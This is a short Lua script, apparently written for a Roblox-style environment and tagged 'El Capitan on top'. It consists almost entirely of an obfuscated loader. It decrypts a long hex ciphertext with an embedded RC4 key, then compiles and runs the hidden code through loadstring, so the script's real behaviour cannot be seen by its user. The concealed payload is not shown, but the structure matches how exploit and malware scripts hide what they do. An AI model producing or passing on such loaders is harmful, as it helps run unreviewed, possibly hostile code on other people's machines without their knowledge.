--[[ ⚓ El Capitan on top ]]
local k="da6b5dd57abf5b22ba300c2545b93f8a3014da9337463b8df921b2717a797185"
local d="c60b5a5e0e2c476dc3cdb4cc7229e738b34274e330e54ed3b108e10ef97b2f15dd120b24e64b61f46760994c82348aa5eb78da6964c88108f95ad700ecf9932fadc30a475c1342ee72fd64257ca408ef0a235f28a073317b09fadeb2d6d5e333027d0a92237ab58b5b405cdc9bd5112a3a8dd1f8062331846eb9ae433515f8634e1a68cc4c4c232531806b570780512889a341a02e6714ad7ad5fd3513d25a178fd7d9ecefc9a070efc057ae64f61296cff6188f479c7baa88d9a840b7712fe495d2a9e4885135a5be9c255fb0535a10a070ae45ffbc08766cb43e8ac4149e718a4f4f304befe1543d8feea74bbec2f1c88e3960922e3c18d620ae06728e2302bf44efc887bc37541342c14ad4325b4bcc6c3650dcb11b133ba63d8041e9b81e19441f262d212d89abe8312178073e84bb31a139dc8af253035d524c209396e393ab9219f2257d06c7d22573919b6d437cf4f40a35f7e8af71c9d167a9c64f86557b4a2f4e4a97be76ea3934877f42ac21264e9cd1d3e9f533a8d46c07c44f06f2653a0910e8101aee69f4c16fb10583d2815b1eec3f0844c941b849931e474bb6d132c2a40971bd423f320a04b0f0e7f5a8bc410705e73d4686da4aff7c32be3dd6366f93fa7a2c7e64af7938b3c66c69193dd47365eedeac6c28a674b8d27cef0c3c8b4ee0344dd73d605dd2f4"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
